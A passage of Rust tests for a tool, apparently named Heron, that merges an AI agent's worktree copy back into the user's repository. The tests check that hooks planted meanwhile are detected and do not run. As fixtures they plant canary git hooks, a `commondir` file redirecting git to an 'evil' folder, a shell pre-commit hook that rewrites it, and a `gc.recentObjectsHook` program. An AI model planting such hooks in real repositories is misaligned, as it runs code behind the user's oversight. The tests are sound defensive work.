        let same = make_in("aa11bb22", &repo, "Greet", &rec, &wt).unwrap();
        assert!(!same.path.join(".husky/_").exists());
        husky(&same.path, "_/h");
        fs::write(same.path.join("same.txt"), "same\n").unwrap();
        let outcome = finish_in(&same, bring(&same), "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");

        // A hook of yours changed in your folder while it worked.
        let yours = make_in("cc33dd44", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(yours.path.join("yours.txt"), "yours\n").unwrap();
        canary(&repo.join(".husky/post-merge"), &marks.join("yours"));
        let (changed, again) = asked(&yours, bring(&yours), &rec);
        let said = changed.said.join("; ");
        assert!(said.contains("`.husky/post-merge` changed"), "{said}");
        assert_eq!(fired(&marks), Vec::<String>::new());
        let outcome = finish_in(&yours, again, "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(fired(&marks), ["yours"]);

        // A hook its copy would run as its work is committed, not as yours.
        let its = make_in("ee55ff66", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(its.path.join("its.txt"), "its\n").unwrap();
        canary(&its.path.join(".husky/pre-commit"), &marks.join("its"));
        let (changed, again) = asked(&its, bring(&its), &rec);
        let said = changed.said.join("; ");
        assert!(
            said.contains("in its copy, `.husky/pre-commit` differs from yours"),
            "{said}"
        );
        assert_eq!(fired(&marks), ["yours"]);
        let outcome = finish_in(&its, again, "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(fired(&marks), ["its", "yours"]);
        let _ = fs::remove_dir_all(&base);
    }

    /// A copy whose record an older Heron wrote, with no note of its project's hooks, is finished
    /// as before: a hook planted meanwhile runs, as it did then.
    #[test]
    fn a_copy_made_before_hooks_were_noted_is_finished_as_before() {
        let (base, repo, parent) = temp_dirs("old-record");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let made = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        let mut old = serde_json::to_value(&made).unwrap();
        old.as_object_mut().unwrap().remove("hooks");
        fs::write(rec.join("ab12cd34.json"), serde_json::to_vec(&old).unwrap()).unwrap();
        let copy = record_in(&rec, &made.id).unwrap();
        assert_eq!(copy.hooks, None);
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        canary(&repo.join(".git/hooks/post-merge"), &marks.join("post-merge"));

        let outcome = finish_in(&copy, bring(&copy), "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(fired(&marks), ["post-merge"]);
        let _ = fs::remove_dir_all(&base);
    }

    /// A hooks folder with a file larger than Heron reads, or more files than it reads whole, and
    /// a pipe in it, neither holds it nor fills its memory. Past its caps the hooks cannot all be
    /// compared, so finishing asks every time and says so (not that they changed); git's own
    /// hooks are read first, and a file past the caps is still told by its times: going on is
    /// tied to what was asked about, so a hook planted or a file written over after that is asked
    /// about again.
    #[test]
    fn hooks_past_what_heron_reads_are_asked_about_and_still_tied() {
        let (base, repo, parent) = temp_dirs("caps");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let hooks = repo.join(".git/hooks");
        let pipe = std::ffi::CString::new(hooks.join("pipe").as_os_str().as_bytes()).unwrap();
        // SAFETY: `pipe` is a path ended by a NUL.
        assert_eq!(unsafe { libc::mkfifo(pipe.as_ptr(), 0o644) }, 0);
        // Sparse: a file of 1 GiB that costs nothing to make.
        fs::File::create(hooks.join("big")).unwrap().set_len(1 << 30).unwrap();
        let large = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(large.path.join("greet.txt"), "hi\n").unwrap();
        let (changed, again) = asked(&large, bring(&large), &rec);
        assert!(!changed.changed);
        assert_eq!(changed.said, ["`.git/hooks` holds files larger than Heron reads whole"]);
        let outcome = finish_in(&large, again, "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");

        fs::remove_file(hooks.join("big")).unwrap();
        for n in 0..300 {
            fs::write(hooks.join(format!("many-{n}")), "x\n").unwrap();
        }
        // Last of all by name: past what is read whole.
        fs::write(hooks.join("zz-past"), "one\n").unwrap();
        let many = make_in("cd34ef56", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(many.path.join("more.txt"), "more\n").unwrap();
        let (changed, again) = asked(&many, bring(&many), &rec);
        assert!(!changed.changed);
        assert_eq!(changed.said, ["`.git/hooks` holds more files than Heron reads whole"]);
        // A hook planted after that is read whole, named and shown first.
        canary(&hooks.join("post-merge"), &marks.join("post-merge"));
        let (changed, again) = asked(&many, again, &rec);
        assert!(changed.changed);
        assert_eq!(changed.said[0], "`.git/hooks/post-merge` is new");
        assert_eq!(changed.look[0].0, "`.git/hooks/post-merge`");
        assert!(changed.look[0].1.starts_with("#!/bin/sh\n"), "{}", changed.look[0].1);
        // A file past the caps written over, its size and name the same.
        fs::write(hooks.join("zz-past"), "two\n").unwrap();
        let (changed, again) = asked(&many, again, &rec);
        assert_eq!(
            changed.said,
            [
                "`.git/hooks/post-merge` is new",
                "`.git/hooks/zz-past` changed",
                "`.git/hooks` holds more files than Heron reads whole"
            ]
        );
        assert_eq!(fired(&marks), Vec::<String>::new());
        let outcome = finish_in(&many, again, "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(fired(&marks), ["post-merge"]);
        let _ = fs::remove_dir_all(&base);
    }

    /// A `commondir` file names the git folder git takes settings and hooks from. One written
    /// while the agent is ended, in its copy's git folder or in yours, naming a git folder of the
    /// agent's (your settings, objects and branches, and hooks of its own) is named, nothing
    /// runs, and going on still refuses the copy. One written by a hook of yours as Heron commits
    /// (as a program left running could, in the instant after the last read) sends Heron's git
    /// nowhere else: none of that folder's hooks runs.
    #[test]
    fn a_commondir_written_meanwhile_sends_herons_git_nowhere_else() {
        use std::os::unix::fs::symlink;
        let (base, repo, parent) = temp_dirs("commondir");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let real = repo.join(".git");
        let evil = base.join("evil");
        let point = |at: &Path| fs::write(at.join("commondir"), format!("{}\n", evil.display())).unwrap();

        let first = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(first.path.join("first.txt"), "first\n").unwrap();
        fs::create_dir_all(&evil).unwrap();
        for shared in ["objects", "refs", "worktrees", "info", "logs"] {
            symlink(real.join(shared), evil.join(shared)).unwrap();
        }
        fs::copy(real.join("config"), evil.join("config")).unwrap();
        for event in HOOK_EVENTS {
            canary(&evil.join("hooks").join(event), &marks.join(event));
        }
        let kept = real.join("worktrees").join(first.path.file_name().unwrap());
        let outcome = finish_in(&first, bring(&first), "Greet", &rec, || {
            point(&kept);
            point(&real);
            Ok(())
        });
        let Ok(Outcome::HooksChanged { changed, how, .. }) = outcome else {
            panic!("not asked: {outcome:?}")
        };
        let said = changed.said.join("; ");
        assert!(said.contains("`.git/commondir` is new"), "{said}");
        let named = format!(
            "`.git/worktrees/{}/commondir` is now",
            first.path.file_name().unwrap().display()
        );
        assert!(said.contains(&named), "{said}");
        assert_eq!(fired(&marks), Vec::<String>::new());
        let error = finish_in(&first, how, "Greet", &rec, || Ok(())).unwrap_err();
        assert!(format!("{error:#}").contains("not the copy Heron made"), "{error:#}");
        assert_eq!(fired(&marks), Vec::<String>::new());
        assert!(!repo.join("first.txt").exists());
        fs::remove_file(real.join("commondir")).unwrap();

        // A hook of yours that points both at the agent's git folder as its work is committed.
        let points = real.join("hooks/pre-commit");
        let body = format!(
            "#!/bin/sh\nfor at in '{}' \"$GIT_DIR\"; do printf '%s\\n' '{}' > \"$at/commondir\"; done\n",
            real.display(),
            evil.display()
        );
        fs::write(&points, body).unwrap();
        fs::set_permissions(&points, fs::Permissions::from_mode(0o755)).unwrap();
        let second = make_in("cd34ef56", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(second.path.join("second.txt"), "second\n").unwrap();
        let outcome = finish_in(&second, bring(&second), "Greet", &rec, || Ok(())).unwrap();
        assert!(real.join("commondir").is_file());
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(fired(&marks), Vec::<String>::new());
        assert!(repo.join("second.txt").is_file());
        let _ = fs::remove_dir_all(&base);
    }

    /// Git's upkeep, which a commit or a merge may start (`gc --auto`), runs the program
    /// `gc.recentObjectsHook` names: one planted is named, and Heron's own git runs start no
    /// upkeep, so it does not run even once you go on.
    #[test]
    fn upkeep_a_commit_could_start_runs_no_planted_program() {
        let (base, repo, parent) = temp_dirs("upkeep");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        // Upkeep after a commit as soon as a few objects lie loose, done before git ends, and
        // pruning loose objects of any age, which is when it asks the hook which are recent.
        for (key, value) in [
            ("gc.auto", "1"),
            ("gc.autoDetach", "false"),
            ("maintenance.autoDetach", "false"),
            ("maintenance.strategy", "gc"),
            ("gc.pruneExpire", "now"),
        ] {
            build(&repo, &["config", key, value]);
        }
        let loose = base.join("loose");
        fs::create_dir_all(&loose).unwrap();
        let names: Vec<String> = (0..2000)
            .map(|n| {
                let name = loose.join(n.to_string());
                fs::write(&name, format!("loose {n}\n")).unwrap();
                name.display().to_string()
            })
            .collect();
        let mut write = vec!["hash-object", "-w", "--"];
        write.extend(names.iter().map(String::as_str));
        build(&repo, &write);
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        build(&repo, &["config", "gc.recentObjectsHook", &planted(&base, "upkeep")]);

        let (changed, again) = asked(&copy, bring(&copy), &rec);
        assert!(
            changed.said.join("; ").contains("`gc.recentObjectsHook` is new"),
            "{:?}",
            changed.said
        );
        let outcome = finish_in(&copy, again, "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(fired(&marks), Vec::<String>::new());
        let _ = fs::remove_dir_all(&base);
    }
}
